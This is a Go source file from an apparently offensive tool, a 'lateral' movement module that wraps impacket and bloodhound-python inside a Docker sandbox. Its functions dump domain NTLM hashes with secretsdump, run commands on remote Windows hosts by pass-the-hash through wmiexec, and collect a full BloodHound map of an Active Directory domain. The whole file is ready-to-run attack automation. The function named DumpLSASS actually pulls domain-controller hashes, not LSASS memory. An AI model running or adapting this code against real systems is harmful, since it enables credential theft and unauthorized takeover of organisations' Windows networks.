package lateral

import (
	"context"
	"fmt"
	"regexp"
	"strings"

	"github.com/0xP4X/drogonclaw-go/internal/sandbox"
)

func shellQuote(s string) string {
	return strings.ReplaceAll(s, "'", "'\\''")
}

// ensureImpacket installs impacket inside the sandbox.
func ensureImpacket(ctx context.Context, sb *sandbox.Docker) error {
	installCmd := "if ! python3 -c 'import impacket' &> /dev/null; then apt-get update && apt-get install -y python3-impacket python3-pip && pip3 install --break-system-packages bloodhound; fi"
	if _, err := sb.Execute(ctx, installCmd); err != nil {
		return fmt.Errorf("failed to install impacket/bloodhound: %v", err)
	}
	return nil
}

// DumpLSASS extracts NT hashes and cached credentials from a target Windows machine
// using impacket's secretsdump.py over SMB. Requires valid credentials (password or NTLM hash).
// Provide either password or ntlmHash (not both); ntlmHash takes priority if both given.
func DumpLSASS(ctx context.Context, target, user, domain, password, ntlmHash string, sb *sandbox.Docker) (string, error) {
	if target == "" || user == "" {
		return "", fmt.Errorf("target and user are required")
	}
	if domain == "" {
		domain = "."
	}

	if err := ensureImpacket(ctx, sb); err != nil {
		return "", err
	}

	var authArg string
	if ntlmHash != "" {
		parts := strings.Split(ntlmHash, ":")
		switch len(parts) {
		case 1:
			authArg = fmt.Sprintf("-hashes :%s", parts[0])
		default:
			lm := parts[0]
			if lm == "" {
				lm = "aad3b435b51404eeaad3b435b51404ee"
			}
			authArg = fmt.Sprintf("-hashes %s:%s", lm, parts[len(parts)-1])
		}
		cmd := fmt.Sprintf("secretsdump.py %s '%s/%s@%s' -just-dc-ntlm 2>&1", authArg, shellQuote(domain), shellQuote(user), shellQuote(target))
		out, err := sb.Execute(ctx, cmd)
		if err != nil {
			return "", fmt.Errorf("secretsdump (hash auth) failed: %v\nOutput: %s", err, out)
		}
		return fmt.Sprintf("=== Credential Dump: %s (%s/%s) ===\n%s", target, domain, user, out), nil
	}

	if password == "" {
		return "", fmt.Errorf("either password or ntlm_hash is required")
	}
	cmd := fmt.Sprintf("secretsdump.py '%s/%s:%s@%s' -just-dc-ntlm 2>&1", shellQuote(domain), shellQuote(user), shellQuote(password), shellQuote(target))
	out, err := sb.Execute(ctx, cmd)
	if err != nil {
		return "", fmt.Errorf("secretsdump (password auth) failed: %v\nOutput: %s", err, out)
	}
	return fmt.Sprintf("=== Credential Dump: %s (%s/%s) ===\n%s", target, domain, user, out), nil
}

// PassTheHash automates lateral movement using extracted hashes via impacket.
func PassTheHash(ctx context.Context, targetIP, user, hash, cmd string, sb *sandbox.Docker) (string, error) {
	if err := ensureImpacket(ctx, sb); err != nil {
		return "", err
	}

	parts := strings.Split(hash, ":")
	var ntlm string
	if len(parts) >= 4 {
		ntlm = parts[2] + ":" + parts[3]
	} else {
		ntlm = hash
	}

	if !reNTLMHash.MatchString(ntlm) {
		return "", fmt.Errorf("invalid NTLM hash format")
	}
	execCmd := fmt.Sprintf("wmiexec -hashes %s %s@%s '%s'", ntlm, shellQuote(user), shellQuote(targetIP), shellQuote(cmd))
	out, err := sb.Execute(ctx, execCmd)
	if err != nil {
		return "", fmt.Errorf("pass-the-hash execution failed: %v\nOutput: %s", err, out)
	}
	if adFailureMarker(out) {
		return "", fmt.Errorf("WMI exec did not succeed (authentication or execution error):\n%s", strings.TrimSpace(out))
	}

	return fmt.Sprintf("[+] wmiexec command executed and returned output (confirm the command actually ran on target):\n%s", out), nil
}

var reNTLMHash = regexp.MustCompile(`(?i)^(?:[a-f0-9]{32}:[a-f0-9]{32}|[a-f0-9]{32})$`)

// adFailureMarker detects impacket/AD tool failure text so a failed
// authentication is not reported as successful lateral movement.
func adFailureMarker(out string) bool {
	low := strings.ToLower(out)
	for _, marker := range []string{"traceback", "access is denied", "logon failure", "invalid credentials", "error:", "status_logon_failure"} {
		if strings.Contains(low, marker) {
			return true
		}
	}
	return false
}

// BloodHoundCollect deploys bloodhound-python to map out the AD domain.
func BloodHoundCollect(ctx context.Context, domain, dcIP, username, password, hash string, sb *sandbox.Docker) (string, error) {
	if err := ensureImpacket(ctx, sb); err != nil {
		return "", err
	}

	authArg := ""
	if hash != "" {
		parts := strings.Split(hash, ":")
		var ntlm string
		if len(parts) >= 4 {
			ntlm = parts[2] + ":" + parts[3]
		} else {
			ntlm = hash
		}
		authArg = fmt.Sprintf("--hashes %s", ntlm)
	} else if password != "" {
		authArg = fmt.Sprintf("-p '%s'", shellQuote(password))
	}

	cmd := fmt.Sprintf("cd /tmp && bloodhound-python -d %s -u '%s' %s -dc %s -c All --zip", shellQuote(domain), shellQuote(username), authArg, shellQuote(dcIP))

	out, err := sb.Execute(ctx, cmd)
	if err != nil {
		return "", fmt.Errorf("bloodhound collection failed: %v\nOutput: %s", err, out)
	}
	zips, _ := sb.Execute(ctx, `ls -1t /tmp/*.zip 2>/dev/null | head -5`)
	if strings.TrimSpace(zips) == "" {
		return "", fmt.Errorf("bloodhound reported no error but produced no zip archive; collection not verified:\n%s", strings.TrimSpace(out))
	}

	return fmt.Sprintf("=== BloodHound Collection Complete ===\n[+] Archive(s) in sandbox:\n%s\n\nTool output:\n%s\n[i] Download the zip for import.", strings.TrimSpace(zips), out), nil
}
